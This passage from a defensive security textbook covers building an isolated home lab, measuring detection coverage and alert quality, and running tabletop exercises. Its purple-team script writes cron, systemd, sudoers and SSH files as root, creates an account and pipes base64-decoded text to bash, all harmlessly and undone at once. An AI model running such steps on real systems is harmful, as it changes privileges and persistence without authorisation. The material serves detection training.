4. **(M)** Extend `linux_triage.sh` to collect each user's shell history files and the list of files in `/tmp` and `/dev/shm`, with their timestamps. Where in the volatility order do they belong?
5. **(M)** Build your own FAT image with `mkfs.vfat` and mtools, delete two files, overwrite part of one by writing a new file, and see which deleted file `icat` can still recover intact. Explain the result.
6. **(H)** Make `custody.py` harder to tamper with: add a command that prints the hash of the newest entry for recording in the case ticket, and a `verify` option that checks the log against such a recorded value. What attack does this stop that hash chaining alone does not?


## Chapter 15. Building a Home Blue-Team Lab

Defensive skills grow fastest when you can break things safely: run an attack technique, see what your logs recorded, write a detection, and run the technique again to prove the detection works. A home lab gives you that loop. This chapter shows how to plan one on ordinary hardware, which free tools to use, how to keep it isolated, how to generate realistic activity, and a ladder of projects that exercise everything in this book. Two worked examples, both run for this book, show the purple-team loop and how to verify that your lab is really isolated.

### 15.1 Ground rules

- **Only your own systems.** Run attack simulations only against machines you own or are explicitly authorised to test. Your lab is the place for that; your employer's network, your neighbour's Wi-Fi and the internet are not.
- **Isolate the lab** from your home network and the internet, except when you deliberately allow updates.
- **No real data.** Use made-up users, made-up documents and test credentials you use nowhere else.
- **Live malware needs extra care.** This book's exercises do not need real malware. If you later analyse samples, use a dedicated, isolated environment with no shared folders, clipboard or network path to anything you care about, and follow the guidance of the platform that provides the samples.
- **Licences.** Microsoft offers time-limited evaluation versions of Windows Server and Windows Enterprise for testing; use those rather than unlicensed copies.

### 15.2 Hardware and hypervisor

Memory is the constraint that matters most. A rough guide:

| Budget | What it runs comfortably |
| --- | --- |
| 16 GB RAM laptop | A small SIEM (Wazuh) plus one Windows and one Linux VM, run a few at a time |
| 32 GB RAM | The full lab below: a domain controller, a Windows workstation, a Linux server, an attacker VM and a SIEM |
| 64 GB RAM or a second-hand server | Security Onion with network monitoring alongside everything else |

Use an SSD with at least 250 GB free; SIEMs and Windows VMs are disk-hungry. A refurbished small-form-factor PC or an old workstation makes an excellent always-on lab host.

**Hypervisors.** VirtualBox (free, runs everywhere), VMware Workstation Pro (free of charge since 2024), Hyper-V (built into Windows Pro and Enterprise), KVM with virt-manager on Linux, or Proxmox VE on a dedicated machine. Pick the one you know; all of them support isolated virtual networks and snapshots, which are the two features you need.

A cloud lab avoids hardware costs but adds risk: lab machines on the internet get attacked within minutes, and forgotten instances run up bills. If you use the cloud, restrict inbound access to your own IP address, set a budget alert, and shut everything down when you finish.

### 15.3 Network design

A good starter lab has four zones, each an isolated virtual network ("host-only" or "internal" in most hypervisors):

| Zone | Machines | Purpose |
| --- | --- | --- |
| Management | SIEM (Wazuh or Security Onion) | Receives logs from every other zone; the only place you log in to analyse |
| Corporate | Windows Server domain controller, Windows 11 workstation | Active Directory, Sysmon, the Windows logging from Chapters 3 and 5 |
| Servers | Ubuntu server with a web application | Linux hardening (Chapter 2), auditd, web logs |
| Attacker | Kali Linux or another testing distribution | Runs simulations against the other zones; never reaches your home network |

Route between zones through a small firewall VM (pfSense or OPNsense, both free) so you can practise segmentation (Chapter 4) and collect firewall logs. Give the lab no route to your home network. When machines need updates, enable a NAT connection for that VM only, update, then disable it again. Take a **snapshot** of every VM once it is built and configured, so you can return to a clean state after each experiment.

### 15.4 Choosing a SIEM

| Tool | Strengths | Notes |
| --- | --- | --- |
| Wazuh | Free and open source; agents for Windows, Linux and macOS; file integrity monitoring, vulnerability detection, ready-made rules | The easiest start. Its quickstart suggests about 4 vCPUs and 8 GB of RAM for a small all-in-one install |
| Security Onion | Free platform combining network monitoring (Suricata, Zeek, full packet capture) with log management and case tools | Closest to a real SOC, but the most demanding; check its documentation for current hardware minimums |
| Elastic Stack | Elasticsearch, Kibana and Elastic Agent, with a free tier that includes detection rules | Very flexible; more assembly required |
| Splunk Free | The query language used in many SOCs (Chapter 6 converted Sigma rules to it) | Limited to 500 MB of data per day and lacks some features of paid editions |

Any of these works for this book's exercises. If you want one recommendation, start with Wazuh, and add Security Onion when you have the memory for network monitoring.

### 15.5 Telemetry

A lab teaches you most when its logging resembles a well-run organisation's:

- **Windows:** Sysmon with a maintained community configuration (for example SwiftOnSecurity's sysmon-config or Olaf Hartong's sysmon-modular), the audit policy and PowerShell logging from Chapter 5, and the Wazuh or Elastic agent to ship the logs.
- **Linux:** auditd with rules like Chapter 2's, authentication and web server logs, and the agent.
- **Network:** Suricata and Zeek on a mirrored port or the firewall VM, as in Chapter 7 (Security Onion includes both).
- **Firewall:** logs from pfSense or OPNsense sent to the SIEM by syslog.

Then check the time on every machine (Chapter 5): a lab with clocks that disagree produces timelines that make no sense.

### 15.6 Generating activity

An empty lab produces empty logs. Three sources of realistic activity:

**Attack simulation frameworks.** Atomic Red Team, maintained by Red Canary, is a library of small, documented tests mapped to MITRE ATT&CK techniques, each with prerequisites and a cleanup step. On Windows, its PowerShell runner (Invoke-AtomicRedTeam; install it by following the project's documentation) works like this (not run here):

```powershell
Invoke-AtomicTest T1053.005 -ShowDetailsBrief              # list the tests for scheduled tasks
Invoke-AtomicTest T1053.005 -TestNumbers 1 -GetPrereqs     # install anything the test needs
Invoke-AtomicTest T1053.005 -TestNumbers 1                 # run the test
Invoke-AtomicTest T1053.005 -TestNumbers 1 -Cleanup        # undo it
```

Read each test before you run it: some download tools or change security settings, which is fine in an isolated lab VM and never acceptable elsewhere. MITRE Caldera goes further, chaining techniques into automated adversary emulations.

**Public datasets.** When you want realistic attack data without generating it, recorded datasets are excellent: Splunk's Boss of the SOC (BOTS) datasets, the Open Threat Research Forge's Security-Datasets project (recorded Windows telemetry for many ATT&CK techniques), and the packet captures with written analyses at malware-traffic-analysis.net. Treat any capture that contains malware traffic with care, and analyse it with tools, not by extracting and opening its files.

**Normal activity.** Log in as different users, browse, share files and run scheduled jobs. Detections are only useful if they stay quiet during normal work, and you can only learn that with normal activity in the logs.

**Practice platforms.** Hosted blue-team exercises, such as CyberDefenders, Blue Team Labs Online, LetsDefend and the SOC paths on TryHackMe, complement a home lab with investigations someone else designed. Offerings and prices change, so check what each currently provides.

### 15.7 Worked example: the purple-team loop

The core lab skill is a short loop: simulate a technique, check whether you saw it, fix the gap, repeat. This script runs six harmless simulations of common Linux persistence and evasion techniques on a lab machine, undoing each immediately, and then asks auditd whether the rules from Chapter 2 recorded them:

```bash
#!/bin/bash
# purple_check.sh: run harmless simulations of common Linux attacker techniques in a LAB machine,
# then check whether auditd recorded each one under the expected rule key. Run as root.
# Every simulation is benign and is undone immediately. Never run this on a production system.
set -u
export LC_ALL=C
MARK="purple-$$"            # unique marker so we only count our own events
RESULTS=()

check() {   # check <technique> <description> <audit-key> <marker-to-find> <start-time>
    local tech=$1 desc=$2 key=$3 marker=$4 start=$5 n
    sleep 1
    n=$(ausearch -k "$key" -ts $start -i 2>/dev/null | grep -c -- "$marker")
    if [ "$n" -gt 0 ]; then RESULTS+=("$tech|$desc|$key|DETECTED ($n records)")
    else RESULTS+=("$tech|$desc|$key|GAP: no matching audit record"); fi
}
now() { date '+%x %T'; }   # the date format ausearch expects in the C locale

# T1053.003 Scheduled task: cron. Writes a cron file that contains only a comment.
t=$(now); echo "# $MARK harmless test" > /etc/cron.d/$MARK; rm -f /etc/cron.d/$MARK
check T1053.003 "cron file created" persistence "$MARK" "$t"

# T1543.002 Create or modify system process: systemd service. Unit file is never enabled or started.
t=$(now); printf '[Unit]\nDescription=%s\n' "$MARK" > /etc/systemd/system/$MARK.service
rm -f /etc/systemd/system/$MARK.service
check T1543.002 "systemd unit created" persistence "$MARK" "$t"

# T1098.004 Account manipulation: SSH authorized keys. Creates and removes an empty file.
t=$(now); mkdir -p /root/.ssh; touch /root/.ssh/$MARK; rm -f /root/.ssh/$MARK
check T1098.004 "file written in /root/.ssh" persistence "$MARK" "$t"

# T1136.001 Create account: local account, deleted straight away.
t=$(now); useradd -M -s /usr/sbin/nologin "${MARK//-/}" && userdel "${MARK//-/}"
check T1136.001 "local user created" identity "comm=useradd" "$t"

# T1548.003 Abuse elevation control: sudoers. File holds only a comment, so it grants nothing.
t=$(now); echo "# $MARK harmless test" > /etc/sudoers.d/$MARK; chmod 0440 /etc/sudoers.d/$MARK
rm -f /etc/sudoers.d/$MARK
check T1548.003 "sudoers.d file created" privilege "$MARK" "$t"

# T1027 Obfuscated command: base64-decoded shell command (it only runs 'true').
t=$(now); echo "dHJ1ZSAjIHB1cnBsZQ==" | base64 -d | bash
check T1027 "base64-decoded command run" root_cmd "base64" "$t"

printf '%-10s %-28s %-12s %s\n' TECHNIQUE TEST "AUDIT KEY" RESULT
for r in "${RESULTS[@]}"; do IFS='|' read -r a b c d <<< "$r"; printf '%-10s %-28s %-12s %s\n' "$a" "$b" "$c" "$d"; done
```

On the book's test virtual machine, with the Chapter 2 audit rules loaded:

```text
$ sudo ./purple_check.sh
TECHNIQUE  TEST                         AUDIT KEY    RESULT
T1053.003  cron file created            persistence  DETECTED (3 records)
T1543.002  systemd unit created         persistence  DETECTED (3 records)
T1098.004  file written in /root/.ssh   persistence  DETECTED (4 records)
T1136.001  local user created           identity     DETECTED (6 records)
T1548.003  sudoers.d file created       privilege    DETECTED (5 records)
T1027      base64-decoded command run   root_cmd     GAP: no matching audit record
```

Five techniques were recorded under the expected rule keys. The obfuscated command was not, and the reason is instructive. The Chapter 2 rule `root_cmd` records commands run as root *by a person who logged in* (it requires the audit login ID, `auid`, to be a real user). The script ran from a session with no login ID, as a service or a scheduled job would, so the rule did not apply; and even if it had, nothing in the rule looks at what the command does. The gap is real: malware launched by a compromised service would not be caught this way. Options to close it are an audit rule that records every `execve` (very noisy, so filter it in the SIEM), an EDR or Sysmon for Linux, which record process creation with command lines, and a SIEM rule for `base64 -d` piped into a shell. Whichever you choose, rerun the script to prove the gap is closed. Two details from building this example: `ausearch` wants dates in the format of the current locale (`%x`), and every check counts only records containing a unique marker, so earlier activity cannot produce a false "detected".

### 15.8 Worked example: proving the lab is isolated

Isolation is easy to get wrong, for example by leaving a NAT adapter enabled or letting lab machines reach services on the hypervisor host. Rather than trusting the configuration, test it from inside the lab:

```python
#!/usr/bin/env python3
"""lab_isolation_check.py: confirm a lab machine can reach what it should, and nothing else.

Run it on each lab VM after building the lab, and again after any network change.
Each line of the targets file is:  allow|block  host  port  description
"""
import socket
import sys


def reachable(host, port, timeout=2.0):
    try:
        with socket.create_connection((host, int(port)), timeout=timeout):
            return True, "connected"
    except socket.timeout:
        return False, "timed out"
    except OSError as e:
        return False, e.strerror or str(e)


def main(path):
    failures = 0
    print(f"{'expect':<7}{'target':<24}{'result':<10}{'detail':<24}description")
    for line in open(path):
        line = line.split("#", 1)[0].strip()
        if not line:
            continue
        expect, host, port, desc = line.split(None, 3)
        ok_conn, detail = reachable(host, port)
        good = ok_conn == (expect == "allow")
        failures += not good
        print(f"{expect:<7}{host + ':' + port:<24}{'OK' if good else 'FAIL':<10}{detail:<24}{desc}")
    print(f"\n{failures} problem(s) found" if failures else "\nisolation as expected")
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main(sys.argv[1])
```

The targets file lists what each lab machine should and should not reach:

```text
# expect  host           port  description
allow     10.99.0.1      9200  SIEM search API
allow     10.99.0.1      1514  SIEM log intake
block     10.99.0.1      8080  hypervisor host's web admin page
block     192.168.1.1    443   home router admin page (home network)
block     1.1.1.1        443   direct internet access
block     8.8.8.8        53    direct DNS to the internet over TCP
```

To test the script for this book we built a miniature lab on the test machine: a Linux network namespace stood in for a lab VM, connected by a virtual cable to the host, which ran stand-in services for the SIEM's ports and a web admin page. The first run found a problem:

```text
$ python3 lab_isolation_check.py lab_targets.txt
expect target                  result    detail                  description
allow  10.99.0.1:9200          OK        connected               SIEM search API
allow  10.99.0.1:1514          OK        connected               SIEM log intake
block  10.99.0.1:8080          FAIL      connected               hypervisor host's web admin page
block  192.168.1.1:443         OK        Network is unreachable  home router admin page (home network)
block  1.1.1.1:443             OK        Network is unreachable  direct internet access
block  8.8.8.8:53              OK        Network is unreachable  direct DNS to the internet over TCP

1 problem(s) found
exit 1
```

The lab had no route to the home network or the internet, as intended, but it could reach the host's web admin page. The fix is a host firewall that accepts only the SIEM ports from the lab interface:

```text
#!/usr/sbin/nft -f
# lab_host.nft: on the machine that hosts the SIEM, accept only the SIEM ports from the lab network
# and drop everything else the lab sends to this host. Lab traffic arrives on interface veth-host
# here; on a real hypervisor use your lab bridge (for example virbr1 or vmnet2).
table inet labguard {
    chain input {
        type filter hook input priority 0; policy accept;
        iifname != "veth-host" accept
        ct state established,related accept
        tcp dport { 9200, 1514 } accept
        udp dport 1514 accept
        log prefix "lab-to-host-drop: " level info
        drop
    }
}
```

```text
$ sudo nft -c -f lab_host.nft && echo "nft -c: OK"
nft -c: OK
$ sudo nft -f lab_host.nft     # on the SIEM host
$ python3 lab_isolation_check.py lab_targets.txt
expect target                  result    detail                  description
allow  10.99.0.1:9200          OK        connected               SIEM search API
allow  10.99.0.1:1514          OK        connected               SIEM log intake
block  10.99.0.1:8080          OK        timed out               hypervisor host's web admin page
block  192.168.1.1:443         OK        Network is unreachable  home router admin page (home network)
block  1.1.1.1:443             OK        Network is unreachable  direct internet access
block  8.8.8.8:53              OK        Network is unreachable  direct DNS to the internet over TCP

isolation as expected
exit 0
```

Now the admin page times out (the firewall drops the packets silently) and everything else is as expected. Rerun this check whenever you change the lab's networking.

### 15.9 A ladder of lab projects

Work up through these; each one exercises chapters of this book.

1. Build the SIEM and enrol one Linux and one Windows machine. Confirm logs arrive with correct timestamps (Chapters 5 and 15).
2. Harden the Linux server with Chapter 2's configuration and run Lynis before and after.
3. Build the domain, apply Chapter 3's baseline and run the AD account review against your lab users.
4. Run `purple_check.sh`, then the Atomic Red Team tests for five techniques of your choice on Windows, and record which your SIEM detected.
5. Write Sigma rules for two of the gaps you found, convert them for your SIEM and add tests in the style of Chapter 6.
6. Mirror traffic to Suricata and Zeek, replay `lab.pcap` from Chapter 7, and find the beacon in your own SIEM.
7. Load a BOTS or Security-Datasets dataset and run three hunts from Chapter 8 against it.
8. Scan your lab with a vulnerability scanner, then prioritise the findings with Chapter 9's method.
9. Run a tabletop of the ransomware playbook (Chapter 13) using your lab's real machines and logs, then practise containment on a lab workstation.
10. Image a lab VM's disk, capture its memory, and work through Chapter 14's analysis steps.

### 15.10 Keeping the lab safe and useful

- Snapshot before every experiment and revert afterwards.
- Keep lab credentials unique and lab VMs patched; an old, vulnerable VM that accidentally gets a network path is a liability.
- Power off what you are not using; besides saving memory, an off machine cannot be attacked.
- Keep a lab notebook: what you built, what you ran, what you saw and what you changed. It becomes your portfolio when you apply for defensive roles (Chapter 16).

### Key points

- A home lab lets you run the simulate, detect, fix and retest loop that builds real defensive skill.
- Memory is the main constraint; 32 GB runs a complete small lab.
- Isolate the lab from your home network and the internet, and prove the isolation with a test rather than trusting the configuration.
- Wazuh is the easiest SIEM to start with; Security Onion adds network monitoring at a higher hardware cost.
- Use Atomic Red Team, Caldera, public datasets and normal activity to give your detections something to find, and something to ignore.
- Investigate every gap: the reason a technique was missed often reveals a blind spot that matters in production too.

### Exercises

1. **(E)** Why must a lab contain normal user activity as well as attack simulations?
2. **(E)** List three ways a supposedly isolated lab VM might still reach your home network.
3. **(M)** Add a seventh simulation to `purple_check.sh` for T1070.006 (timestomping): create a file in `/etc/cron.d`, set its modification time back a year with `touch -d`, and remove it. Which audit key should record it, and does the result tell you about the timestamp change?
4. **(M)** Extend `lab_isolation_check.py` to test UDP reachability for the SIEM's syslog port. Why is a UDP test less conclusive than a TCP one?
5. **(M)** Design the lab for a 16 GB laptop: which VMs would you build, how much memory would each get, and which chapters' exercises could you still do?
6. **(H)** Close the T1027 gap from Section 15.7 in your own lab, using one of the three options described, and prove it with the script. Then measure the cost: how many extra events per hour does your choice generate on an idle server?


## Chapter 16. Running a Defensive Program

The previous chapters covered techniques. This one is about turning them into a program: deciding what to protect first, organising people and processes, measuring whether things are getting better, testing yourself before attackers do, and explaining all of it to the people who fund it. Whether you are the first security hire at a small company or an analyst wondering why your SOC works the way it does, these are the ideas that separate a collection of tools from a defence that improves year after year. Two worked examples, both run for this book, show how to measure detection coverage and alert quality.

### 16.1 Frameworks: borrowing a structure

You do not need to invent a program's structure. Three frameworks are widely used, and they complement each other:

- **NIST Cybersecurity Framework (CSF) 2.0**, published in February 2024, organises security outcomes into six functions: **Govern**, **Identify**, **Protect**, **Detect**, **Respond** and **Recover**. Govern, new in version 2.0, covers strategy, roles, policy and supply-chain risk. The CSF says *what* outcomes to achieve, not how, which makes it a good map for describing your program to leadership.
- **CIS Critical Security Controls v8.1** list 18 controls with specific safeguards, grouped into three Implementation Groups. Implementation Group 1 (IG1), 56 safeguards, is described as essential cyber hygiene and is the right starting point for a small organisation.
- **ISO/IEC 27001:2022** specifies a certifiable information security management system: the governance, risk assessment and continual improvement process around your controls, with a catalogue of 93 controls in its Annex A. Organisations pursue it when customers or regulators want independent assurance.

A practical approach: use CIS IG1 as your first technical checklist, the CSF functions to report progress, and ISO 27001 if and when you need certification. The defensive chapters of this book map onto the CSF roughly as follows: hardening and secure development to Protect, logging, detection, monitoring and hunting to Detect, incident response and forensics to Respond, and recovery planning to Recover.

### 16.2 Start from risk, not from tools

A common failure is to buy tools first and ask what they protect later. Start instead with four questions:

1. **What matters most?** The systems and data whose loss would hurt the organisation badly: customer data, payment systems, the production environment, the identity system that controls everything else.
2. **Who is likely to attack, and how?** For most organisations: criminal groups using phishing, stolen credentials and exposed vulnerabilities, ending in ransomware or fraud. Threat intelligence (Chapter 8) refines this for your sector.
3. **Where are we weakest?** An honest assessment against a framework, plus what recent incidents and tests revealed.
4. **What would most reduce the risk for the effort?** Usually the basics: asset inventory, MFA everywhere (phishing-resistant for administrators), patching of internet-facing systems (Chapter 9), good backups that attackers cannot delete, EDR on endpoints, and central logging.

Write the answers down as a short risk register with an owner for each risk, and revisit it at least quarterly.

### 16.3 Organising security operations

**Who watches the alerts?** Three common models:

| Model | Suits | Trade-offs |
| --- | --- | --- |
| In-house SOC | Large organisations, or those with strict data or regulatory needs | Full control and context; expensive, and covering 24 hours a day, 7 days a week needs at least five or six analysts per seat on rotation |
| Managed detection and response (MDR) or managed security service provider (MSSP) | Small and medium organisations | Round-the-clock coverage at lower cost; the provider lacks your business context, so agree clearly who contains what and how fast |
| Hybrid | Many mid-sized organisations | Provider covers nights and first triage; your team handles investigation, tuning and response |

Whichever you choose, someone internal must own detection quality, incident response and the relationship with any provider. Outsourcing monitoring does not outsource accountability.

**Tiers and their limits.** Traditional SOCs use tiers: tier 1 triages alerts, tier 2 investigates, tier 3 hunts and engineers detections. Tiering can trap junior analysts in repetitive triage and lead to burnout. Many teams now rotate people between triage, detection engineering and hunting, and automate repetitive enrichment (looking up an IP's reputation, a user's manager, a host's owner) with security orchestration, automation and response (SOAR) tools or simple scripts, so people spend their time on judgement.

**Runbooks.** Every alert rule should have a short runbook: what the alert means, how to triage it, what the common benign causes are, and when to escalate (Chapter 6). Runbooks make triage consistent and let new analysts contribute quickly.

### 16.4 Managing detections as a portfolio

Detections are code that ages. Systems change, attackers adapt, and rules that were precise last year flood the queue this year. Manage them as a portfolio with two regular checks.

**Worked example: coverage of priority techniques.** Coverage asks: for the techniques most likely to be used against us, do we have a detection, and has it been tested? This script reads a list of priority techniques (from threat intelligence), the Sigma rules and their tests from Chapter 6, and an inventory of other detections from Chapters 2, 7 and 15 with how each was tested:

```python
#!/usr/bin/env python3
"""coverage.py: which priority ATT&CK techniques do our detections cover, and are they tested?

Inputs: a CSV of priority techniques (from threat intelligence, Chapter 8), a folder of Sigma rules
(tags like attack.t1059.001), the Sigma test file from Chapter 6, and a CSV of other detections
(audit rules, IDS signatures, scripts) with the evidence that they were tested.
A detection for a parent technique (T1110) counts for a sub-technique (T1110.001) and vice versa.
"""
import csv
import sys
from collections import defaultdict
from pathlib import Path

import yaml


def related(a, b):
    return a == b or a.startswith(b + ".") or b.startswith(a + ".")


def load_detections(rules_dir, tests_file, other_csv):
    tested_rules = set((yaml.safe_load(open(tests_file)) or {}).keys())
    dets = []
    for path in sorted(Path(rules_dir).glob("*.yml")):
        for doc in yaml.safe_load_all(open(path)):
            if not doc or "title" not in doc:
                continue
            techs = [t.split(".", 1)[1].upper() for t in doc.get("tags", []) if t.startswith("attack.t")]
            dets.append({"name": doc["title"], "techs": techs,
                         "tested": f"rules/{path.name}" in tested_rules})
    for row in csv.DictReader(open(other_csv)):
        dets.append({"name": row["name"], "techs": row["techniques"].split(";"),
                     "tested": bool(row["tested"].strip())})
    return dets


def main(priority_csv, rules_dir, tests_file, other_csv):
    dets = load_detections(rules_dir, tests_file, other_csv)
    by_tactic = defaultdict(lambda: [0, 0, 0])
    print(f"{'technique':<11}{'name':<40}{'status':<20}detections")
    for p in csv.DictReader(open(priority_csv)):
        hits = [d for d in dets if any(related(p["technique"], t) for t in d["techs"])]
        if not hits:
            status = "NOT COVERED"
        elif any(d["tested"] for d in hits):
            status = "covered, tested"
        else:
            status = "covered, untested"
        counts = by_tactic[p["tactic"]]
        counts[0] += 1
        counts[1] += bool(hits)
        counts[2] += status == "covered, tested"
        names = "; ".join(d["name"] for d in hits[:2]) + (f" (+{len(hits) - 2})" if len(hits) > 2 else "")
        print(f"{p['technique']:<11}{p['name'][:38]:<40}{status:<20}{names}")
    print(f"\n{'tactic':<22}{'priority':>9}{'covered':>9}{'tested':>8}")
    tot = [0, 0, 0]
    for tactic, (n, cov, tst) in by_tactic.items():
        print(f"{tactic:<22}{n:>9}{cov:>9}{tst:>8}")
        tot = [tot[0] + n, tot[1] + cov, tot[2] + tst]
    print(f"{'total':<22}{tot[0]:>9}{tot[1]:>9}{tot[2]:>8}   "
          f"({100 * tot[1] // tot[0]}% covered, {100 * tot[2] // tot[0]}% covered and tested)")


if __name__ == "__main__":
    main(*sys.argv[1:5])
```

```text
$ python3 coverage.py priority_techniques.csv rules tests.yml other_detections.csv
technique  name                                    status              detections
T1566.001  Spearphishing attachment                NOT COVERED         
T1078      Valid accounts                          covered, tested     SSH Password Login From an External Address
T1110      Brute force                             covered, tested     SSH Brute Force Followed by Successful Login; SSH Password Login From an External Address
T1558.003  Kerberoasting                           covered, tested     Kerberos Service Ticket Requested With RC4 Encryption
T1003.001  LSASS memory dumping                    NOT COVERED         
T1204.002  User runs a malicious file              covered, tested     Office Application Spawns a Command Shell
T1059.001  PowerShell                              covered, tested     Office Application Spawns a Command Shell; PowerShell Started With an Encoded Command (+1)
T1053.003  Cron job                                covered, tested     auditd key persistence
T1136.001  Local account created                   covered, tested     auditd key identity
T1543.002  Systemd service                         covered, tested     auditd key persistence
T1027      Obfuscated commands                     covered, tested     PowerShell Started With an Encoded Command
T1021.001  Remote desktop                          NOT COVERED         
T1071.001  Command and control over web protocols  covered, tested     Suricata sid 9000002 PowerShell user agent; beacon_detect.py
T1048      Exfiltration over another protocol      covered, tested     Suricata sid 9000003 long DNS label
T1486      Data encrypted for impact               NOT COVERED         

tactic                 priority  covered  tested
initial-access                2        1       1
credential-access             3        2       2
execution                     2        2       2
persistence                   3        3       3
defense-evasion               1        1       1
lateral-movement              1        0       0
command-and-control           1        1       1
exfiltration                  1        1       1
impact                        1        0       0
total                        15       11      11   (73% covered, 73% covered and tested)
```

Four priority techniques have no detection at all: spearphishing attachments, LSASS memory dumping, remote desktop lateral movement and ransomware encryption. Those are the next detection engineering tasks, probably in that order of likelihood. But read the "covered" rows with suspicion too. T1027, obfuscated commands, shows as covered and tested because of the PowerShell encoded-command rule, yet Chapter 15's purple-team check showed the same technique going unseen on Linux. A tick against a technique ID says that *some* detection exists for *some* form of it on *some* platform. Add a platform column to your inventory and count coverage per platform, and treat any coverage figure as a prompt for questions, not a score to maximise. MITRE's ATT&CK Navigator can colour a matrix from the same data for presentations.

**Worked example: alert quality.** Quality asks: which rules are worth the analyst time they consume? This script reads an export of closed alerts with their disposition and triage time (the data here is synthetic, generated by `make_alerts.py`, listed in Appendix D):

```python
#!/usr/bin/env python3
"""alert_quality.py: per-rule alert volume, precision and analyst time, with a suggested action.

Input: an export of closed alerts with columns rule, disposition (true_positive,
benign_true_positive or false_positive) and triage_minutes.
A benign true positive means the rule matched what it was written for, but the activity was
authorised (an administrator running an encoded script, say). It is a tuning target, not a rule bug.
"""
import csv
import statistics
import sys
from collections import defaultdict


def suggest(n, tp, btp, days):
    precision = tp / n
    per_day = n / days
    if tp == 0 and n >= 30:
        if btp > n / 2:
            return "fix the cause or exclude it: matches are authorised activity"
        return "rewrite or retire: no true positives"
    if precision < 0.05 and per_day >= 2:
        return "tune: high volume, low precision" + ("; mostly benign, add exclusions" if btp > n / 2 else "")
    if precision < 0.2:
        return "review: precision below 20%"
    return "keep"


def main(path, days=90):
    days = int(days)
    rows = defaultdict(list)
    for r in csv.DictReader(open(path)):
        rows[r["rule"]].append(r)
    print(f"{'rule':<50}{'alerts':>7}{'/day':>6}{'TP':>5}{'prec.':>7}{'hours':>7}  suggestion")
    total_hours = wasted = 0
    for rule, alerts in sorted(rows.items(), key=lambda kv: -len(kv[1])):
        n = len(alerts)
        tp = sum(a["disposition"] == "true_positive" for a in alerts)
        btp = sum(a["disposition"] == "benign_true_positive" for a in alerts)
        minutes = [int(a["triage_minutes"]) for a in alerts]
        hours = sum(minutes) / 60
        total_hours += hours
        wasted += sum(int(a["triage_minutes"]) for a in alerts if a["disposition"] != "true_positive") / 60
        print(f"{rule[:49]:<50}{n:>7}{n / days:>6.1f}{tp:>5}{tp / n:>7.0%}{hours:>7.1f}  {suggest(n, tp, btp, days)}")
    print(f"\n{sum(map(len, rows.values()))} alerts, {total_hours:.0f} analyst hours in {days} days; "
          f"{wasted:.0f} hours ({wasted / total_hours:.0%}) went on alerts that were not true positives")


if __name__ == "__main__":
    main(*sys.argv[1:])
```

```text
$ python3 alert_quality.py alerts.csv
rule                                               alerts  /day   TP  prec.  hours  suggestion
PowerShell Started With an Encoded Command            610   6.8    7     1%   64.9  tune: high volume, low precision; mostly benign, add exclusions
Impossible Travel Sign-in                             240   2.7   12     5%   67.0  review: precision below 20%
Kerberos Service Ticket Requested With RC4 Encryp      95   1.1    0     0%   24.8  fix the cause or exclude it: matches are authorised activity
Antivirus Detection Not Cleaned                        48   0.5   38    79%    8.6  keep
New Inbox Forwarding Rule to External Domain           21   0.2    7    33%    6.3  keep
Office Application Spawns a Command Shell              14   0.2    4    29%    7.0  keep
SSH Brute Force Followed by Successful Login            6   0.1    3    50%    3.5  keep

1034 alerts, 182 analyst hours in 90 days; 164 hours (90%) went on alerts that were not true positives
```

Ninety per cent of 182 analyst hours over the quarter went on alerts that were not true positives, and three rules account for most of it:

- **PowerShell encoded command**: almost seven alerts a day, mostly *benign true positives*, meaning the rule matched exactly what it was written to find but the activity was authorised (here, management tools running encoded scripts). Adding precise exclusions for those tools, as Chapter 6 did for SCCM, removes most of the volume without blinding the rule.
- **Kerberos RC4**: no true positives in 90 days, almost all matches authorised. The right fix is usually not to retire the rule but to remove the cause, by moving the legacy service accounts to AES encryption (Chapter 3), after which any remaining RC4 request becomes highly suspicious.
- **Impossible travel**: 5% precision. Typical causes are VPN exit points and mobile networks; enrich the rule with known corporate egress addresses before deciding anything.

The suggestions are prompts for review, never automatic decisions. A rule that fires once a year on a real intrusion can be worth more than all the others combined, so never retire a rule on precision alone without asking what it protects against and whether another detection covers that.

### 16.5 Metrics that matter

Good metrics show whether risk is going down and help you decide what to do next. Bad metrics (number of alerts handled, number of attacks blocked at the firewall) are easy to count and say little about risk.

| Area | Metric | Source in this book |
| --- | --- | --- |
| Exposure | Percentage of internet-facing systems patched within your service level target for known exploited vulnerabilities | Chapter 9 |
| Identity | Percentage of accounts with MFA; percentage of administrators with phishing-resistant MFA | Chapter 3 |
| Visibility | Percentage of assets sending logs to the SIEM; percentage of endpoints with EDR | Chapters 5 and 6 |
| Detection | Priority techniques covered and tested, per platform | Section 16.4 |
| Detection quality | Precision per rule; analyst hours on non-true-positive alerts | Section 16.4 |
| Response | Median and outlier times to detect, contain and recover; who or what detected each incident | Chapter 13 |
| Resilience | Percentage of critical systems with tested restores in the last quarter | Chapter 13 |
| People | Phishing report rate (reports divided by simulated phishing emails delivered), not just click rate | Section 16.7 |

Report trends over time, not single numbers, and pair each metric with a target and an owner. When a metric improves, ask whether risk actually fell or people learned to game the measure.

### 16.6 Testing yourself

Waiting for real incidents to find weaknesses is expensive. Test regularly, in increasing order of realism and cost:

- **Tabletop exercises** walk a team through a scenario in a meeting room or video call. They test decisions, communication and plans, not technology, and they are cheap enough to run every quarter.
- **Purple-team exercises** pair attack simulation with defenders watching in real time, as in Chapter 15 but on production-like systems with agreed scope. Each technique ends with "did we see it, and if not, why not?".
- **Penetration tests** have specialists find and exploit vulnerabilities within an agreed scope and time. The sister books in this series cover how testers work, which helps defenders get value from a test.
- **Red-team exercises** emulate a real adversary against the whole organisation, often unannounced to defenders, to test detection and response end to end. They suit mature programs; without the basics in place, a red team simply confirms what you already know.

All offensive testing needs written authorisation from someone entitled to give it, an agreed scope and rules of engagement, and a way to stop the test immediately.

**Running a tabletop.** Choose a realistic scenario (ransomware and business email compromise are good first choices), invite the people who would really be involved, including legal, communications and an executive, and prepare four to six *injects*: new pieces of information revealed one at a time. For example:

| Time | Inject | Questions for the group |
| --- | --- | --- |
| Monday 07:40 | The help desk reports several users cannot open files on the shared drive; file names end in `.locked` | Who is called first? Who declares an incident, and at what severity? |
| 08:15 | EDR shows the same encryption process on 40 servers, including a backup server | What do we isolate, and who authorises disconnecting sites? |
| 09:30 | A ransom note threatens to publish stolen HR data in 72 hours | Who decides about notification and law enforcement? What do we tell staff? |
| 11:00 | A journalist emails asking for comment | Who speaks for us, and what do they say? |
| Day 2 | Backups from 10 days ago are clean, but restoring everything will take a week | Which services come back first, and how do we run the business meanwhile? |

